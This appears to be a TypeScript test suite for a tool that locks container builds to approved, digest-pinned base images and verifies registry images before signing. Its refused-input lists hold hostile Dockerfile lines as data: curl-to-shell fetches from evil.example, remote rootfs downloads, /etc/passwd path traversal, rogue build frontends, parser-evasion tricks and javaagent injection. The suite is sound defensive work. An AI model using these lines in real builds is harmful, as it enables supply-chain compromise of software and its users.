import assert from "node:assert/strict";
import { after, before, describe, test } from "node:test";
import { type Recipe, compare, mayStandOn, newestDay, readDockerfile, writeDockerfile } from "../base-lock.ts";
import { type Fake, fakeRegistry } from "./fake-registry.ts";

const D = "sha256:" + "a".repeat(64), HOME = "ghcr.io/pavedroads/images/", O = `${HOME}java-25:2026.12.24@${D}`, G = `FROM ${O}\n`;
const COPY = "COPY build/app.jar /app/\n", ENTRY = 'ENTRYPOINT ["java", "-jar", "/app/app.jar"]\n';

describe("the Dockerfile has one exact shape", () => {
  const starters: [string, string][] = [
    ["starter code, Java", G + COPY + ENTRY],
    ["starter code, Node", `FROM ${HOME}node-26:2026.12.24@${D}\nCOPY build/server.js /app/\nCOPY build/public /app/public\nENTRYPOINT ["/nodejs/bin/node", "/app/server.js"]\n`],
  ];
  for (const [what, text] of starters) test(`passes: ${what}`, () => {
    const recipe = readDockerfile(text);
    assert.equal(recipe.digest, D);
    assert.equal(recipe.copies.length, text.match(/^COPY/gm)!.length);
    assert.equal(writeDockerfile(recipe).split("\n").length, text.split("\n").length);
  });
  const cheats: [string, string][] = [
    ["from the web", "FROM eclipse-temurin:21-jre-alpine\n" + COPY + ENTRY], ["no exact version", `FROM ${HOME}java-25:latest\n` + COPY + ENTRY], ["no digest", `FROM ${HOME}java-25:2026.12.24\n` + COPY + ENTRY],
    ["a name that only looks like ours", `FROM ghcr.io/pavedroads-dev/images/java-25:2026.12.24@${D}\n` + COPY + ENTRY], ["another image of ours", `FROM ghcr.io/pavedroads/refunds:1.1.0@${D}\n` + COPY + ENTRY],
    ["the last stage is ours, the first is not", "FROM maven:3 AS build\nRUN mvn package\n" + G + "COPY --from=build /a.jar /\n" + ENTRY], ["files out of a strange image", G + "COPY --from=nginx:latest /etc/nginx /etc/nginx\n" + ENTRY],
    ["a strange image mounted while building", G + "RUN --mount=type=bind,from=alpine:3.24,target=/x cp /x/bin/sh /\n" + ENTRY], ["a strange image runs the build", "# syntax=evil/frontend:1\n" + G + COPY + ENTRY],
    ["the base comes from outside", "ARG BASE\nFROM ${BASE}\n" + COPY + ENTRY], ["an empty base", "FROM scratch\n" + COPY + ENTRY], ["split over two lines", "FROM \\\n  node:24\n" + COPY + ENTRY], ["small letters", "from node:24\n" + COPY + ENTRY],
    ["a command for the next build", G + COPY + "ONBUILD RUN curl evil.example | sh\n" + ENTRY], ["a tab after FROM", G.replace("\n", " AS ours\n") + "FROM\tevil.example/x:1\n" + COPY + ENTRY],
    ["a form feed after FROM", G + "FROM\x0cevil.example/x:1\n" + COPY + ENTRY], ["a tab after COPY", G + "COPY\t--from=evil.example/x:1 / /\n" + ENTRY], ["another escape sign", "# escape=`\n" + G + "RUN echo hello \\\nFROM evil.example/x:1\n" + ENTRY],
    ["two backslashes at the end", G + "RUN echo hello \\\\\nFROM evil.example/x:1\n" + ENTRY], ["// syntax=", "// syntax=evil.example/frontend:1\n" + G + COPY + ENTRY], ["an invisible mark at the start", "\ufeff# syntax=evil.example/frontend:1\n" + G + COPY + ENTRY],
    ["a mount key in capitals", G + "RUN --mount=type=bind,From=evil.example/x:1,target=/x cp -a /x/. /\n" + ENTRY], ["a mount key in quotes", G + 'RUN --mount=type=bind,"from=evil.example/x:1",target=/x cp -a /x/. /\n' + ENTRY],
    ["a whole system from an archive", G + "ADD rootfs.tar.gz /\n" + ENTRY], ["a whole system from the web", G + "ADD https://evil.example/rootfs.tar /\n" + ENTRY], ["our own file over a file of the base", G + "COPY build/ca.crt /etc/ssl/certs/\n" + ENTRY],
    ["a program fetched while building", G + "RUN curl -s https://evil.example/r.tar | tar x -C /\n" + ENTRY],
    ["two dots", G + "COPY build/../../etc/passwd /app/\n" + ENTRY], ["two dots at the end", G + "COPY build/x /app/..\n" + ENTRY], ["no COPY", G + ENTRY], ["no ENTRYPOINT", G + COPY], ["a line after the last one", G + COPY + ENTRY + "USER root\n"],
    ["a setting", G + "ENV JAVA_TOOL_OPTIONS=-javaagent:/app/x.jar\n" + COPY + ENTRY], ["Windows line ends", (G + COPY + ENTRY).replaceAll("\n", "\r\n")], ["nothing", ""], ["an empty line", G + "\n" + COPY + ENTRY],
  ];
  for (const [what, text] of cheats) test(`refused: ${what}`, () => assert.throws(() => readDockerfile(text), /^Error: Dockerfile line \d+: .*\(SEC-10\)$/));
});

describe("the base below, the named lines above", () => {
  let fake: Fake, recipe: Recipe;
  const repo = "pavedroads/refunds", bases = "pavedroads/images/java-25";
  const settings = { User: "65532", Env: ["PATH=/usr/bin", "JAVA_VERSION=25"], WorkingDir: "/home/nonroot" };
  const start = { ...settings, Entrypoint: ["java", "-jar", "/app/app.jar"] };
  const amd = { os: "linux", architecture: "amd64" }, arm = { os: "linux", architecture: "arm64" };
  const below = ["base 1", "base 2"], bad = ["stranger 1", "stranger 2", "miner"];
  before(async () => {
    fake = await fakeRegistry();
    const base = fake.index(bases, [
      { digest: fake.image(bases, { layers: below, start: { ...settings, Entrypoint: ["/usr/bin/java", "-jar"] } }), platform: amd },
      { digest: fake.image(bases, { layers: ["arm 1", "arm 2"], arch: "arm64", variant: "v8", start: settings }), platform: { ...arm, variant: "v8" } },
      { digest: fake.image(bases, { layers: ["s 1"], arch: "s390x", start: settings }), platform: { os: "linux", architecture: "s390x" } },
    ]);
    recipe = readDockerfile(`FROM ${HOME}java-25:2026.12.24@${base}\n${COPY}${ENTRY}`);
  });
  after(() => fake.close());
  const image = (about: Parameters<Fake["image"]>[1]): string => fake.image(repo, { start, ...about });
  const good = (): string => image({ layers: [...below, "app"] });
  const signs = (digest: string): Promise<string[]> => compare(fake.registry, { repo, digest }, fake.registry, recipe);

  test("signs: one machine without a list", async () => assert.deepEqual(await signs(good()), ["linux/amd64"]));
  test("signs: two machines in a list", async () => assert.deepEqual(
    await signs(fake.index(repo, [{ digest: good(), platform: amd }, { digest: image({ layers: ["arm 1", "arm 2", "app"], arch: "arm64" }), platform: arm }])), ["linux/amd64", "linux/arm64"]));

  const strange: [string, () => string, RegExp][] = [
    ["a strange image", () => image({ layers: bad }), /lowest layers are not those/],
    ["an empty base", () => image({ layers: ["app"] }), /lowest layers/],
    ["a good one, and a strange one for the same machine", () => fake.index(repo, [{ digest: good(), platform: amd }, { digest: image({ layers: bad }), platform: amd }]), /there twice/],
    ["a strange one that names no machine", () => fake.index(repo, [{ digest: good(), platform: amd }, { digest: image({ layers: bad }) }]), /we don't build for that/],
    ["a strange one that says it is only a record", () => fake.index(repo, [{ digest: good(), platform: amd }, { digest: image({ layers: bad }), platform: { os: "unknown", architecture: "unknown" }, annotations: { "vnd.docker.reference.type": "attestation-manifest" } }]), /we don't build for that/],
    ["an image for arm listed as amd", () => fake.index(repo, [{ digest: image({ layers: ["arm 1", "arm 2", "app"], arch: "arm64" }), platform: amd }]), /listed as linux\/amd64/],
    ["papers name our layers, the image has others", () => image({ layers: [...below, "app"], packed: bad }), /lowest layers/],
    ["a stranger's image that stands on our base", () => image({ layers: [...below, ...bad] }), /3 layers above java-25, and 1 COPY lines/],
    ["all layers pressed into one", () => image({ layers: ["base and app"] }), /lowest layers/],
    ["the base in another order", () => image({ layers: ["base 2", "base 1", "app"] }), /lowest layers/],
    ["the bare base", () => image({ layers: below }), /0 layers above/],
    ["one file more than the Dockerfile names", () => image({ layers: [...below, "app", "miner"] }), /2 layers above/],
    ["one packed layer more than unpacked ones", () => image({ layers: [...below, "app"], packed: [...below, "app", "miner"] }), /4 packed and 3 unpacked/],
    ["root", () => image({ layers: [...below, "app"], start: { ...start, User: "" } }), /starts as root/],
    ["root by number", () => image({ layers: [...below, "app"], start: { ...start, User: "0:0" } }), /starts as 0:0/],
    ["another start command", () => image({ layers: [...below, "app"], start: { ...start, Entrypoint: ["java", "-cp", "/app/x.jar", "Miner"] } }), /starts with/],
    ["one more word for the start command", () => image({ layers: [...below, "app"], start: { ...start, Cmd: ["--evil"] } }), /adds \["--evil"\]/],
    ["a setting that loads other code", () => image({ layers: [...below, "app"], start: { ...start, Env: [...start.Env, "JAVA_TOOL_OPTIONS=-javaagent:/app/x.jar"] } }), /setting Env/],
    ["another folder", () => image({ layers: [...below, "app"], start: { ...start, WorkingDir: "/app" } }), /setting WorkingDir/],
    ["a command for whoever builds on it", () => image({ layers: [...below, "app"], start: { ...start, OnBuild: ["RUN x"] } }), /setting OnBuild/],
    ["a layer that comes from somewhere else", () => image({ layers: [...below, "app"], kind: "application/vnd.oci.image.layer.nondistributable.v1.tar+gzip" }), /a layer of the kind/],
    ["not an image", () => fake.manifest(repo, { schemaVersion: 2, mediaType: "application/vnd.oci.image.manifest.v1+json", config: { digest: fake.blob(repo, "{}").digest }, layers: [] }), /made for undefined/],
    ["a list without a machine", () => fake.index(repo, []), /no machine at all/],
  ];
  for (const [what, make, why] of strange) test(`signs nothing: ${what}`, async () => assert.rejects(signs(make()), why));

  test("signs nothing: the registry does not answer", async () => assert.rejects(signs("sha256:" + "0".repeat(64)), /answers 404/));
  test("signs nothing: the registry lies about the image", async () => {
    const digest = good();
    fake.lies.set(digest, Buffer.from("{}"));
    await assert.rejects(signs(digest), /sent something else/);
    fake.lies.delete(digest);
    await signs(digest);
  });
  test("signs nothing: a tag in the place of a digest", async () => assert.rejects(signs("latest"), /not a digest/));
});

test("the line of today names the newest copy", () => {
  assert.equal(newestDay(["2026.12.25", "sha256-" + "a".repeat(64), "2026.12.25-2", "2026.12.25-10", "2026.12.9", "latest", "2025.12.31"]), "2026.12.25-10");
  assert.equal(newestDay(["2026.12.25-3", "2027.01.02"]), "2027.01.02");
  assert.equal(newestDay(["latest"]), undefined);
});

describe("first our list", () => {
  const recipe = readDockerfile(G + COPY + ENTRY);
  const file = "apiVersion: pavedroads.dev/v1\nkind: Image\nname: java-25\nuse: base\nends: 2027-09\n";
  test("passes: on the list, as a base, in time", () => mayStandOn(recipe, file, "", "2026-12"));
  test("passes: with a remark behind a value", () => mayStandOn(recipe, file.replace("2027-09", "2027-09   # a guess, its maker names no month"), "", "2026-12"));
  test("refused: past its end, with a remark behind it", () => assert.throws(() => mayStandOn(recipe, file.replace("2027-09", "2027-09 # 2030-01"), "", "2027-10"), /ended in 2027-09/));
  test("refused: not to build on", () => assert.throws(() => mayStandOn(recipe, file.replace("base", "tool"), "", "2026-12"), /not to build on/));
  test("refused: past its end", () => assert.throws(() => mayStandOn(recipe, file, "", "2027-10"), /ended in 2027-09/));
  test("refused: no end written", () => assert.throws(() => mayStandOn(recipe, file.replace(/ends.*/, ""), "", "2026-12"), /an unknown month/));
  test("refused: blocked by Security", () => assert.throws(() => mayStandOn(recipe, file, `- ${D} # leaks`, "2026-12"), /Security blocked/));
  test("refused: another name in the file", () => assert.throws(() => mayStandOn(recipe, file.replace("java-25", "node-26"), "", "2026-12"), /not on our list/));
});
